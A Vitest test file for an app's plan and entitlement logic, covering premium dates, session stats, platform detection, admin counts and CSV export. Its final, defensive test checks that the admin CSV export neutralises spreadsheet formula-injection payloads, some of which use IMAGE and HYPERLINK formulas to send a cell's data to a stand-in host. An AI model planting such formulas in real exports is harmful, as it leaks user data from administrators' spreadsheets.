import { describe, expect, it } from 'vitest';
import { adminStats, accountsCsv, extendUntil, FREE, isPremium, normaliseEntitlement, planText, platformOf, statsFrom, type AccountRow } from '../plans';

const DAY = 86400000;
const NOW = Date.UTC(2026, 9, 17, 12); // Sat 17 Oct 2026

describe('plans', () => {
  it('free by default and for junk', () => {
    expect(normaliseEntitlement(null)).toEqual(FREE);
    expect(normaliseEntitlement({ plan: 'gold', until: 'x', suspended: 'yes' })).toEqual(FREE);
  });
  it('premium respects end date and lifetime', () => {
    expect(isPremium({ ...FREE, plan: 'premium', until: NOW + DAY }, NOW)).toBe(true);
    expect(isPremium({ ...FREE, plan: 'premium', until: NOW - 1 }, NOW)).toBe(false);
    expect(isPremium({ ...FREE, plan: 'premium', until: null }, NOW)).toBe(true);
    expect(isPremium({ ...FREE, plan: 'free', until: null }, NOW)).toBe(false);
    expect(planText({ ...FREE, plan: 'premium', until: null }, NOW)).toBe('Premium for life');
    expect(planText(FREE, NOW)).toBe('Free plan');
  });
  it('granting extends a running Premium, starts fresh after it ends, keeps lifetime', () => {
    expect(extendUntil(FREE, 30, NOW)).toBe(NOW + 30 * DAY);
    expect(extendUntil({ ...FREE, plan: 'premium', until: NOW + 10 * DAY }, 30, NOW)).toBe(NOW + 40 * DAY);
    expect(extendUntil({ ...FREE, plan: 'premium', until: NOW - 10 * DAY }, 30, NOW)).toBe(NOW + 30 * DAY);
    expect(extendUntil({ ...FREE, plan: 'premium', until: null }, 30, NOW)).toBe(null);
    expect(extendUntil(FREE, null, NOW)).toBe(null);
  });
  it('local stats count only finished, non-deleted sessions', () => {
    const s = statsFrom(
      [
        { startedAt: NOW - 20 * DAY, endedAt: NOW - 20 * DAY + 3600e3 },
        { startedAt: NOW - 2 * DAY, endedAt: NOW - 2 * DAY + 3600e3 },
        { startedAt: NOW - DAY, endedAt: NOW - DAY + 3600e3, deleted: true },
        { startedAt: NOW - 3600e3, endedAt: null },
      ],
      NOW,
    );
    expect(s).toEqual({ sessions: 2, sessionsWeek: 1, firstSessionAt: NOW - 20 * DAY, lastSessionAt: NOW - 2 * DAY + 3600e3 });
    expect(statsFrom([], NOW)).toEqual({ sessions: 0, sessionsWeek: 0, firstSessionAt: null, lastSessionAt: null });
  });
  it('platform from user agent', () => {
    expect(platformOf('Mozilla/5.0 (Linux; Android 14; Pixel 8)')).toBe('android');
    expect(platformOf('Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)')).toBe('ios');
    expect(platformOf('Mozilla/5.0 (Windows NT 10.0; Win64; x64)')).toBe('desktop');
  });
  const row = (p: Partial<AccountRow>): AccountRow => ({ uid: 'u', email: 'a@b.c', name: 'A', createdAt: NOW - 100 * DAY, lastSeenAt: NOW - 100 * DAY, sessions: 0, sessionsWeek: 0, firstSessionAt: null, lastSessionAt: null, platform: 'android', installed: false, version: '3.3.0', ent: FREE, note: '', ...p });
  it('admin stats are real counts', () => {
    const rows = [
      row({ uid: '1', createdAt: NOW - DAY, lastSeenAt: NOW - 3600e3, sessions: 3, sessionsWeek: 3, lastSessionAt: NOW - DAY }),
      row({ uid: '2', createdAt: NOW - 9 * DAY, lastSeenAt: NOW - 2 * DAY, sessions: 10, sessionsWeek: 2, lastSessionAt: NOW - 2 * DAY, ent: { ...FREE, plan: 'premium', until: null } }),
      row({ uid: '3', sessions: 5, lastSessionAt: NOW - 50 * DAY, ent: { ...FREE, suspended: true } }),
    ];
    const s = adminStats(rows, NOW);
    expect(s.users).toBe(3);
    expect(s.newWeek).toBe(1);
    expect(s.openedWeek).toBe(2);
    expect(s.trainedWeek).toBe(2);
    expect(s.premium).toBe(1);
    expect(s.suspended).toBe(1);
    expect(s.sessions).toBe(18);
    expect(s.perTrained).toBe(2.5);
    expect(s.weeks).toHaveLength(8);
    expect(s.weeks.reduce((a, w) => a + w.count, 0)).toBe(2); // the 100-day-old account is before the window
    expect(adminStats([], NOW).perTrained).toBe(null);
  });
  it('csv escapes', () => {
    const csv = accountsCsv([row({ name: 'Adi, "the" lifter', note: 'line1\nline2' })]);
    expect(csv.split('\n')[0]).toContain('uid,email,name');
    expect(csv).toContain('"Adi, ""the"" lifter"');
  });
  it('csv never lets a user plant a spreadsheet formula in the admin export (security audit)', () => {
    // RFC 4180 parse, as a spreadsheet reads a row
    const parse = (line: string) => {
      const out: string[] = [];
      let cur = '';
      let q = false;
      for (let i = 0; i < line.length; i++) {
        const c = line[i];
        if (q) {
          if (c === '"' && line[i + 1] === '"') (cur += '"'), i++;
          else if (c === '"') q = false;
          else cur += c;
        } else if (c === '"') q = true;
        else if (c === ',') out.push(cur), (cur = '');
        else cur += c;
      }
      return [...out, cur];
    };
    for (const name of ['=IMAGE("https://x.example/?d="&B2)', '+1+1', '-1+1', '@SUM(1)', '\t=1', '\r=1', '=HYPERLINK("https://x.example/?"&B2,"open")']) {
      const csv = accountsCsv([row({ name, note: '=1+1' })]);
      const cells = parse(csv.split('\n').slice(1).join('\n'));
      expect(cells[2], name).toBe(`'${name}`);
      expect(cells[cells.length - 1]).toBe("'=1+1");
    }
    // ordinary names are untouched
    expect(parse(accountsCsv([row({ name: 'Aditya Kumar' })]).split('\n')[1])[2]).toBe('Aditya Kumar');
  });
});
